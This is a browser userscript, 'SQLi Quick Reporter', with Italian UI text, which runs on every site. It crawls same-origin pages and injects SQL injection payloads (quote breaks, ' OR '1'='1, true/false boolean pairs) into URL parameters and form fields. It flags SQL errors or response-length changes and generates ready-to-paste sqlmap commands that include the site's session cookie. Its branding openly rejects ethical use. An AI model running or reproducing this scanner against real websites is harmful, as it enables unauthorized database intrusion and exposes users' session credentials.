// ==UserScript==
// @name         SQLi Quick Reporter - Vulnerable 
// @namespace    vodka
// @version      2.2
// @description  Quicky find vulnerable parameters
// @match        *://*/*
// @grant        none
// @run-at       document-idle
// ==/UserScript==

(function () {
    'use strict';

    const CONFIG = {
        PAYLOADS: ["'", "\"", "' OR '1'='1", "' OR 'a'='a"],
        ERROR_PATTERNS: [
            /SQL syntax.*MySQL/i,
            /You have an error in your SQL syntax/i,
            /Unclosed quotation mark after the character string/i,
            /PG::SyntaxError/i,
            /mysql_fetch_array\(\)/i,
            /SQLSTATE\[/i,
            /ODBC SQL Server Driver/i,
            /Fatal error.*on line/i,
            /Oracle Database/i,
            /PostgreSQL/i
        ],
        DELAY_MS: 450,
        MAX_PAGES: 120,
        MAX_REQUESTS: 800,
        STORAGE_KEY: 'sqr_vuln_params_v2',
        DETECT_PCT: 12,
        VERIFY_PCT: 8,
        SQLMAP_DEFAULTS: '--batch --level=2 --risk=1 --threads=2'
    };


    function el(tag, props = {}, html = '') {
        const e = document.createElement(tag);
        Object.assign(e, props);
        if (html) e.innerHTML = html;
        return e;
    }
    function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

    function containsSqlError(text) {
        if (!text) return false;
        for (const re of CONFIG.ERROR_PATTERNS) if (re.test(text)) return true;
        return false;
    }


    function ensureLauncher() {
        if (document.getElementById('sqr-launcher-btn')) return;
        const btn = el('button', { id: 'sqr-launcher-btn', title: 'Open SQLi Quick Reporter' });
        Object.assign(btn.style, {
            position: 'fixed',
            right: '12px',
            bottom: '12px',
            width: '64px',
            height: '64px',
            borderRadius: '10px',
            backgroundColor: '#111',
            color: '#fff',
            border: '2px solid #333',
            zIndex: 2147483647,
            boxShadow: '0 10px 30px rgba(0,0,0,.6)',
            cursor: 'pointer',
            fontSize: '14px',
            fontFamily: 'Consolas,monospace'
        });
        btn.textContent = 'SQLr';
        btn.addEventListener('click', togglePanel);
        document.body.appendChild(btn);
    }

    // Panel
    function togglePanel() {
        let panel = document.getElementById('sqr-panel');
        if (panel) { panel.style.display = panel.style.display === 'none' ? 'block' : 'none'; return; }

        panel = el('div', { id: 'sqr-panel' });
        Object.assign(panel.style, {
            position: 'fixed',
            right: '88px',
            bottom: '12px',
            width: '720px',
            maxHeight: '82vh',
            overflow: 'hidden',
            background: '#0a0a0a',
            color: '#fff',
            padding: '12px',
            borderRadius: '10px',
            zIndex: 2147483647,
            fontFamily: 'Consolas, monospace',
            fontSize: '13px',
            boxShadow: '0 14px 45px rgba(0,0,0,0.7)',
            border: '1px solid #333',
            display: 'flex',
            flexDirection: 'column'
        });

        panel.innerHTML = `
            <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:8px">
                <div>
                    <strong style="font-size:15px">SQLi Quick Reporter</strong><br>
                    <small style="color:#bbb">BY VODKA LULZ SECURITY</small>
                </div>
                <div style="display:flex;gap:8px;align-items:center">
                    <button id="sqr-start" style="background:#4caf50;color:#fff;padding:7px 10px;border-radius:6px;border:none;cursor:pointer">Start</button>
                    <button id="sqr-stop" style="background:#ff7043;color:#fff;padding:7px 10px;border-radius:6px;border:none;cursor:pointer">Stop</button>
                    <button id="sqr-clear" style="background:#ff5722;color:#fff;padding:7px 10px;border-radius:6px;border:none;cursor:pointer">Clear</button>
                    <button id="sqr-export" style="background:#1976d2;color:#fff;padding:7px 10px;border-radius:6px;border:none;cursor:pointer">Export</button>
                </div>
            </div>
            <div style="display:flex;gap:10px;align-items:center;margin-bottom:8px">
                <div style="color:#ffb84d">Origin: <strong style="color:#fff">${location.origin}</strong></div>
                <div style="color:#ffb84d">Status: <em id="sqr-status">Idle</em></div>
                <input id="sqr-allowlist" placeholder="Allowlist (comma separated) e.g. /admin,/product" style="flex:1;padding:6px;border-radius:6px;border:1px solid #333;background:#111;color:#fff">
            </div>
            <div style="display:flex;gap:12px;align-items:flex-start;flex:1;min-height:240px">
                <div style="flex:1;display:flex;flex-direction:column;gap:8px">
                    <div style="font-size:13px;color:#bbb">Risultati (202 FOR EVER)</div>
                    <div id="sqr-results" style="flex:1;overflow:auto;padding:8px;background:#070707;border-radius:6px;border:1px solid #222;max-height:350px"></div>
                </div>
                <div style="width:280px;display:flex;flex-direction:column;gap:8px">
                    <div style="color:#bbb;font-size:13px">Progresso</div>
                    <progress id="sqr-progress" max="100" value="0" style="width:100%;height:18px"></progress>
                    <div id="sqr-summary" style="font-size:12px;color:#ffb84d">Nessuna scansione eseguita</div>
                    <div style="font-size:12px;color:#aaa">Note: mostra solo parametri evidenziati come potenzialmente vulnerabili (heuristic)</div>
                </div>
            </div>
            <div style="margin-top:10px;font-size:11px;color:#bbb">FUCK YOU ETICAL </div>
        `;

        document.body.appendChild(panel);

        document.getElementById('sqr-start').addEventListener('click', startScan);
        document.getElementById('sqr-stop').addEventListener('click', stopScan);
        document.getElementById('sqr-clear').addEventListener('click', clearResults);
        document.getElementById('sqr-export').addEventListener('click', exportResults);

        const saved = JSON.parse(localStorage.getItem(CONFIG.STORAGE_KEY) || '[]');
        if (saved && saved.length) renderResults(saved);
        const savedAllow = localStorage.getItem('sqr_allowlist_v1');
        if (savedAllow) document.getElementById('sqr-allowlist').value = savedAllow;
    }


    function message(text, level='info') {

        const summary = document.getElementById('sqr-summary');
        if (!summary) return;
        if (level === 'error') { summary.style.color = '#ff5252'; summary.textContent = text; }
        else if (level === 'success') { summary.style.color = '#4caf50'; summary.textContent = text; }
        else { summary.style.color = '#ffb84d'; summary.textContent = text; }
        console.log(`[SQLr] ${text}`);
    }


    let requestCount = 0;
    async function safeFetch(url, opts = {}) {
        if (++requestCount > CONFIG.MAX_REQUESTS) throw new Error('MAX_REQUESTS reached');
        const defaultOpts = { credentials: 'include', headers: { 'X-Requested-With': 'XMLHttpRequest', 'Accept': 'text/html' } };
        opts = Object.assign({}, defaultOpts, opts);
        try {
            const res = await fetch(url, opts);
            const text = await res.text().catch(()=> '');
            return { status: res.status, text, length: text ? text.length : 0 };
        } catch (e) {
            return { status: 0, text: '', length: 0, error: e.message };
        }
    }


    function detectParamsFromPage(pageUrl, pageHtml) {
        const detections = [];
        try {
            const u = new URL(pageUrl);
            for (const [k] of u.searchParams) detections.push({ type:'GET', url: pageUrl, param: k });
        } catch(e){}
        try {
            const doc = new DOMParser().parseFromString(pageHtml, 'text/html');
            const forms = Array.from(doc.querySelectorAll('form'));
            forms.forEach(f => {
                const method = (f.getAttribute('method')||'GET').toUpperCase();
                const actionAttr = f.getAttribute('action') || pageUrl;
                let action;
                try { action = new URL(actionAttr, pageUrl).toString(); } catch(e){ action = pageUrl; }
                const inputs = Array.from(f.querySelectorAll('input[name],textarea[name],select[name]'))
                    .map(i => ({ name: i.getAttribute('name'), type: (i.getAttribute('type')||i.tagName).toLowerCase() }))
                    .filter(Boolean);
                inputs.forEach(inp => {
                    detections.push({ type:'FORM', method, url: action, param: inp.name, inputs });
                });
            });
        } catch(e){}

        if (detections.length === 0) detections.push({ type:'GET', url: pageUrl, param: 'sqli_test', synthetic: true });
        return detections;
    }


    function buildSqlmapCmd(ctx) {

        let cookie = document.cookie || '';
        const cookiePart = cookie ? ` --cookie "${escapeShell(cookie)}"` : '';
        const baseTech = ' --technique=BE'; // basic
        if (ctx.type === 'GET') {
            try {
                const u = new URL(ctx.url);
                u.searchParams.set(ctx.param, 'INJECT_HERE');
                return `sqlmap -u "${u.toString()}" -p ${escapeShell(ctx.param)} ${CONFIG.SQLMAP_DEFAULTS}${baseTech}${cookiePart}`;
            } catch(e) {
                return `sqlmap -u "${ctx.url}" -p ${escapeShell(ctx.param)} ${CONFIG.SQLMAP_DEFAULTS}${baseTech}${cookiePart}`;
            }
        } else {
            // POST
            const names = ctx.inputs && ctx.inputs.length ? ctx.inputs.map(i=>i.name).filter(Boolean) : [ctx.param];
            const pairs = names.map(n => `${encodeURIComponent(n)}=${n===ctx.param ? 'INJECT_HERE' : '1'}`).join('&');
            return `sqlmap -u "${ctx.url}" --data "${pairs}" -p ${escapeShell(ctx.param)} ${CONFIG.SQLMAP_DEFAULTS}${baseTech}${cookiePart}`;
        }
    }
    function escapeShell(s) { if (!s) return ''; return String(s).replace(/(["`\\$])/g,'\\$1'); }


    function renderResults(results) {
        const container = document.getElementById('sqr-results');
        if (!container) return;
        container.innerHTML = '';
        if (!results || !results.length) {
            container.innerHTML = `<div style="color:#aaa">Nessun parametro vulnerabile trovato.</div>`;
            return;
        }
        if (results.length > 3) {
            const msg = el('div', { style: 'color:#aaa;font-size:12px;font-style:italic;margin-bottom:8px;' });
            msg.textContent = 'More than 3 results found. Use the mouse wheel to scroll and view others.';
            container.appendChild(msg);
        }
        results.forEach(r => {
            const box = el('div', { style: `padding:8px;border-radius:6px;margin-bottom:8px;border:1px solid #222;background:${r.confirmed? '#07260b' : '#1a1506'};color:${r.confirmed? '#a8f0a8' : '#ffdca8'}` });
            box.innerHTML = `
                <div style="font-size:13px"><strong>${escapeHtml(r.url)}</strong></div>
                <div style="font-size:12px;color:${r.confirmed? '#8ce08c' : '#ffc58a'}">Parametro: <strong>${escapeHtml(r.param)}</strong> • Metodo: <strong>${r.method}</strong></div>
                <div style="margin-top:6px;font-family:monospace;background:#00000011;padding:6px;border-radius:4px;color:inherit">${escapeHtml(r.payload)}</div>
                <div style="display:flex;gap:6px;margin-top:8px">
                    <button class="sqr-copy" style="padding:6px;border-radius:6px;border:none;cursor:pointer;background:${r.confirmed? '#2e7d32' : '#6d4c41'};color:#fff">Copia sqlmap</button>
                    <button class="sqr-open" style="padding:6px;border-radius:6px;border:none;cursor:pointer;background:#1976d2;color:#fff">Apri command</button>
                </div>
            `;
            container.appendChild(box);
            const cmd = buildSqlmapCmd(r);
            box.querySelector('.sqr-copy').addEventListener('click', ()=> {
                navigator.clipboard.writeText(cmd).then(()=> message('Comando copiato negli appunti', 'success')).catch(()=> message('Copia fallita', 'error'));
            });
            box.querySelector('.sqr-open').addEventListener('click', ()=> {
                const w = window.open('', '_blank');
                w.document.body.style.background = '#000';
                w.document.body.style.color = '#fff';
                const pre = w.document.createElement('pre');
                pre.style.whiteSpace = 'pre-wrap';
                pre.style.fontFamily = 'monospace';
                pre.style.padding = '12px';
                pre.innerText = cmd;
                w.document.body.appendChild(pre);
            });
        });
    }
    function escapeHtml(s) { if (!s) return ''; return s.replace(/&/g,'&amp;').replace(/</g,'<').replace(/>/g,'>'); }


    let running = false;
    async function startScan() {
        if (running) { message('Scan già in corso', 'info'); return; }
        running = true;
        requestCount = 0;
        document.getElementById('sqr-status') && (document.getElementById('sqr-status').textContent = 'Scanning...');
        message('Preparazione scan...', 'info');
        const allowRaw = document.getElementById('sqr-allowlist') ? document.getElementById('sqr-allowlist').value.trim() : '';
        localStorage.setItem('sqr_allowlist_v1', allowRaw);
        const allowlist = allowRaw ? allowRaw.split(',').map(x=>x.trim()).filter(Boolean) : [];

        // 1) crawl pages
        const toVisit = [location.href];
        const visited = new Set();
        const pages = [];
        while (toVisit.length && pages.length < CONFIG.MAX_PAGES && running) {
            const cur = toVisit.shift();
            if (!cur) continue;
            let norm;
            try { norm = (new URL(cur, location.href)).toString(); } catch(e){ continue; }
            if (visited.has(norm)) continue;
            visited.add(norm);
            if (allowlist.length) {
                let ok = false;
                for (const a of allowlist) if (norm.toLowerCase().includes(a.toLowerCase())) { ok = true; break; }
                if (!ok) continue;
            }
            try {
                if ((new URL(norm)).origin !== location.origin) continue;
            } catch(e){ continue; }
            await sleep(CONFIG.DELAY_MS);
            const r = await safeFetch(norm);
            pages.push({ url: norm, text: r.text || '' });
            // parse links
            try {
                const doc = new DOMParser().parseFromString(r.text, 'text/html');
                const anchors = Array.from(doc.querySelectorAll('a[href]')).map(a => a.getAttribute('href')).filter(Boolean);
                anchors.forEach(href => {
                    try {
                        const u = new URL(href, norm).toString();
                        if (!visited.has(u) && toVisit.indexOf(u) === -1) toVisit.push(u);
                    } catch(e){}
                });
            } catch(e){}
        }

        if (!running) { message('Scan interrotto', 'info'); document.getElementById('sqr-status') && (document.getElementById('sqr-status').textContent = 'Stopped'); running = false; return; }

 
        const tests = []; 
        for (const p of pages) {
            const det = detectParamsFromPage(p.url, p.text);
            for (const d of det) {

                const baseline = (p.text && d.url === p.url) ? p.text.length : 0;
                tests.push(Object.assign({}, d, { baseline }));
            }
        }

        if (!tests.length) {
            renderResults([]);
            message('Nessun parametro da testare', 'info');
            document.getElementById('sqr-status') && (document.getElementById('sqr-status').textContent = 'Idle');
            running = false;
            return;
        }

      
        const vulnerabilities = [];
        const total = tests.length * CONFIG.PAYLOADS.length;
        let done = 0;
        const progress = document.getElementById('sqr-progress');
        progress.value = 0;

        for (const t of tests) {
            if (!running) break;
            for (const payload of CONFIG.PAYLOADS) {
                if (!running) break;
                
                try {
                    let res;
                    if (t.type === 'FORM' && (t.method||'GET').toUpperCase() === 'POST') {
                        
                        const body = new URLSearchParams();
                        const names = t.inputs && t.inputs.length ? t.inputs.map(i=>i.name) : [t.param];
                        for (const n of names) {
                            if (!n) continue;
                            body.set(n, n === t.param ? payload : '1');
                        }
                        await sleep(CONFIG.DELAY_MS);
                        res = await safeFetch(t.url, { method: 'POST', body: body.toString(), headers: { 'Content-Type': 'application/x-www-form-urlencoded' }});
                    } else {
                        const u = new URL(t.url);
                        u.searchParams.set(t.param, payload);
                        await sleep(CONFIG.DELAY_MS);
                        res = await safeFetch(u.toString());
                    }

                    const lenChange = Math.abs((res.length||0) - (t.baseline||0));
                    const pctChange = (t.baseline && t.baseline>0) ? (lenChange / t.baseline) * 100 : 0;
                    const errorDetected = containsSqlError(res.text);
                    const isPotential = pctChange >= CONFIG.DETECT_PCT || errorDetected;

                   
                    if (isPotential) {
                        
                        const verify = await quickVerify(t);
                        const confirmed = verify.likely;
                        const rec = {
                            url: t.url,
                            param: t.param,
                            type: t.type,
                            method: t.type === 'FORM' ? (t.method||'GET') : 'GET',
                            payload: payload,
                            inputs: t.inputs || [],
                            confirmed,
                            verify: verify.details || null,
                            ts: new Date().toISOString()
                        };
                      
                        const existsIdx = vulnerabilities.findIndex(x => x.url===rec.url && x.param===rec.param && x.method===rec.method);
                        if (existsIdx === -1) vulnerabilities.push(rec);
                        else {
                            
                            if (!vulnerabilities[existsIdx].confirmed && rec.confirmed) vulnerabilities[existsIdx] = rec;
                        }
                    }
                } catch (e) {
                    console.error('test error', e);
                } finally {
                    done++;
                    const pct = Math.round((done / total) * 100);
                    if (progress) progress.value = pct;
                    document.getElementById('sqr-status') && (document.getElementById('sqr-status').textContent = `Scanning... ${pct}%`);
                }
            }
        }

    
        running = false;
        document.getElementById('sqr-status') && (document.getElementById('sqr-status').textContent = 'Idle');
        
        localStorage.setItem(CONFIG.STORAGE_KEY, JSON.stringify(vulnerabilities));
        renderResults(vulnerabilities);
        if (vulnerabilities.length) {
            message(`Trovati ${vulnerabilities.length} parametri potenzialmente vulnerabili`, 'success');
        } else {
            message('Nessun parametro vulnerabile trovato', 'info');
        }
    }

    async function quickVerify(t) {
       
        try {
            const trueP = `' AND '1'='1`;
            const falseP = `' AND '1'='2`;
            let r1, r2;
            if (t.type === 'FORM' && (t.method||'GET').toUpperCase() === 'POST') {
                const names = t.inputs && t.inputs.length ? t.inputs.map(i=>i.name) : [t.param];
                const b1 = new URLSearchParams(), b2 = new URLSearchParams();
                for (const n of names) {
                    b1.set(n, n===t.param ? trueP : '1');
                    b2.set(n, n===t.param ? falseP : '1');
                }
                await sleep(CONFIG.DELAY_MS);
                r1 = await safeFetch(t.url, { method:'POST', body: b1.toString(), headers: { 'Content-Type':'application/x-www-form-urlencoded' }});
                await sleep(CONFIG.DELAY_MS);
                r2 = await safeFetch(t.url, { method:'POST', body: b2.toString(), headers: { 'Content-Type':'application/x-www-form-urlencoded' }});
            } else {
                const u1 = new URL(t.url); u1.searchParams.set(t.param, trueP);
                const u2 = new URL(t.url); u2.searchParams.set(t.param, falseP);
                await sleep(CONFIG.DELAY_MS);
                r1 = await safeFetch(u1.toString());
                await sleep(CONFIG.DELAY_MS);
                r2 = await safeFetch(u2.toString());
            }
            const len1 = r1.length||0, len2 = r2.length||0;
            const diff = Math.abs(len1 - len2);
            const pct = Math.max(len1, len2) ? (diff / Math.max(len1,len2)) * 100 : 0;
            const errorDetected = containsSqlError(r1.text) || containsSqlError(r2.text);
            return { likely: pct >= CONFIG.VERIFY_PCT || errorDetected, details: { pct: pct.toFixed(1), errorDetected } };
        } catch(e) {
            return { likely: false, details: null, error: e.message };
        }
    }

    function stopScan() {
        running = false;
        document.getElementById('sqr-status') && (document.getElementById('sqr-status').textContent = 'Stopped');
        message('Scan stoppato', 'info');
    }

    function clearResults() {
        localStorage.removeItem(CONFIG.STORAGE_KEY);
        renderResults([]);
        message('Risultati cancellati', 'info');
        const summary = document.getElementById('sqr-summary');
        if (summary) summary.textContent = 'Nessuna scansione eseguita';
    }

    function exportResults() {
        const data = localStorage.getItem(CONFIG.STORAGE_KEY) || '[]';
        const blob = new Blob([data], { type: 'application/json' });
        const a = el('a', { href: URL.createObjectURL(blob), download: 'sqli_vuln_params.json' });
        document.body.appendChild(a); a.click(); a.remove();
        message('Export effettuato', 'success');
    }

    
    ensureLauncher();
 

    
    window.__sqr = {
        start: startScan,
        stop: stopScan,
        clear: clearResults,
        results: () => JSON.parse(localStorage.getItem(CONFIG.STORAGE_KEY) || '[]'),
        toggle: () => window.dispatchEvent(new Event('sqr-toggle-panel'))
    };

})();
